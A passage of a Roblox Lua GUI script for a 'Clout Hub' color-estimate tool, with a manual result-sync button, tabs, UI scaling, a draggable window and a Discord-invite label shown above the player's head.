        G.ResultDot.BackgroundColor3 = preview.Color
        G.ResultLabel.Text = preview.Name
        task.wait(stepDelay)
        elapsed = elapsed + stepDelay
        stepDelay = math.min(stepDelay + 0.012, 0.18)
    end

    G.ResultColorSquare.BackgroundColor3 = chosen.Color
    G.ResultDot.BackgroundColor3 = chosen.Color
    G.ResultLabel.Text = chosen.Name

    logsCount = logsCount + 1
    G.LogsLabel.Text = "Logs: " .. logsCount
    setStatus("READY", Color3.fromRGB(70, 160, 80))
    addHistory(chosen, "ESTIMATE")

    G.PredictBtn.Text = "ROLL COLOR"
    predicting = false
end

G.PredictBtn.MouseButton1Click:Connect(predict)

G.RecordResultBtn.MouseButton1Click:Connect(function()
    local actual = slots[1]
    if not actual then
        G.RecordResultBtn.Text = "SELECT A COLOR IN SLOT 1 FIRST"
        task.delay(1.5, function()
            if G.RecordResultBtn and G.RecordResultBtn.Parent then
                G.RecordResultBtn.Text = "SYNC SAB COLOR (SELECT SLOT 1)"
            end
        end)
        return
    end

    -- Manual sync: choose the color shown by SAB in slot 1.
    -- This updates the Clout Hub display; it does not read SAB automatically.
    for i = 1, 4 do
        slots[i] = actual
        applySlot(i)
    end

    logsCount = logsCount + 1
    G.LogsLabel.Text = "Logs: " .. logsCount
    G.ResultTitle.Text = "ACTUAL SAB RESULT"
    G.ConfLabel.Text = "MANUALLY SYNCED"
    G.ResultColorSquare.BackgroundColor3 = actual.Color
    G.ResultDot.BackgroundColor3 = actual.Color
    G.ResultLabel.Text = actual.Name
    addHistory(actual, "ACTUAL SAB RESULT")
    G.RecordResultBtn.Text = "SYNCED: " .. string.upper(actual.Name)

    task.delay(1.5, function()
        if G.RecordResultBtn and G.RecordResultBtn.Parent then
            G.RecordResultBtn.Text = "SYNC SAB COLOR (SELECT SLOT 1)"
        end
    end)
end)

----------------------------------------------------------------
-- TABS
----------------------------------------------------------------
local function setTab(tabName)
    G.PredictPage.Visible = (tabName == "Predict")
    G.HistoryPage.Visible = (tabName == "History")

    if tabName == "Predict" then
        G.PredictTabBtn.BackgroundColor3 = Color3.fromRGB(68, 68, 74)
        G.PredictTabBtn.TextColor3       = Color3.fromRGB(255, 255, 255)
        G.HistoryTabBtn.BackgroundColor3 = Color3.fromRGB(32, 32, 36)
        G.HistoryTabBtn.TextColor3       = Color3.fromRGB(190, 190, 198)
    else
        G.HistoryTabBtn.BackgroundColor3 = Color3.fromRGB(68, 68, 74)
        G.HistoryTabBtn.TextColor3       = Color3.fromRGB(255, 255, 255)
        G.PredictTabBtn.BackgroundColor3 = Color3.fromRGB(32, 32, 36)
        G.PredictTabBtn.TextColor3       = Color3.fromRGB(190, 190, 198)
    end
end

G.PredictTabBtn.MouseButton1Click:Connect(function() setTab("Predict") end)
G.HistoryTabBtn.MouseButton1Click:Connect(function() setTab("History") end)
setTab("Predict")

----------------------------------------------------------------
-- UI SCALE
----------------------------------------------------------------
local function setScale(s)
    s = math.clamp(s, 0.3, 1.5)
    G.GuiScale.Scale = s
    G.SizeLabel.Text = math.floor(s * 100 + 0.5) .. "%"
end

G.SizeMinus.MouseButton1Click:Connect(function()
    setScale(G.GuiScale.Scale - 0.05)
end)

G.SizePlus.MouseButton1Click:Connect(function()
    setScale(G.GuiScale.Scale + 0.05)
end)

----------------------------------------------------------------
-- DRAGGABLE WINDOW
----------------------------------------------------------------
local dragging = false
local dragStart, startPos

G.MainFrame.InputBegan:Connect(function(input)
    if input.UserInputType ~= Enum.UserInputType.MouseButton1
        and input.UserInputType ~= Enum.UserInputType.Touch then
        return
    end
    dragging = true
    dragStart = input.Position
    startPos = G.MainFrame.Position

    input.Changed:Connect(function()
        if input.UserInputState == Enum.UserInputState.End then
            dragging = false
        end
    end)
end)

UserInputService.InputChanged:Connect(function(input)
    if not dragging then return end
    if input.UserInputType ~= Enum.UserInputType.MouseMovement
        and input.UserInputType ~= Enum.UserInputType.Touch then
        return
    end

    local delta = input.Position - dragStart
    local s = G.GuiScale.Scale > 0 and G.GuiScale.Scale or 1

    G.MainFrame.Position = UDim2.new(
        startPos.X.Scale,
        startPos.X.Offset + delta.X / s,
        startPos.Y.Scale,
        startPos.Y.Offset + delta.Y / s
    )
end)

----------------------------------------------------------------
-- PLAYER HEAD DISCORD LABEL
----------------------------------------------------------------
local DISCORD_INVITE = "https://discord.gg/HZ5xqaZ2Z"

local function addHeadDiscord(character)
    local head = character:WaitForChild("Head", 10)
    if not head then return end

    local oldTag = head:FindFirstChild("InvisibleHubDiscord")
    if oldTag then oldTag:Destroy() end

    local billboard = Instance.new("BillboardGui")
    billboard.Name = "InvisibleHubDiscord"
    billboard.Adornee = head
    billboard.AlwaysOnTop = true
    billboard.Size = UDim2.new(0, 220, 0, 30)
    billboard.StudsOffset = Vector3.new(0, 2.6, 0)
    billboard.Parent = head

    local label = Instance.new("TextLabel")
    label.Name = "Invite"
    label.BackgroundColor3 = Color3.fromRGB(18, 18, 20)
    label.BackgroundTransparency = 0.15
    label.BorderSizePixel = 0
    label.Size = UDim2.new(1, 0, 1, 0)
    label.FontFace = boldFont()
    label.Text = DISCORD_INVITE
    label.TextColor3 = Color3.fromRGB(225, 225, 230)
    label.TextScaled = true
    label.Parent = billboard
    addCorner(label, 6)
    addStroke(label, Color3.fromRGB(95, 95, 102), 0.15, 1)
end

if player.Character then
    task.spawn(addHeadDiscord, player.Character)
end
player.CharacterAdded:Connect(addHeadDiscord)

----------------------------------------------------------------
-- MOUNT
----------------------------------------------------------------
G.CloutHub.Parent = playerGui

return G.CloutHub
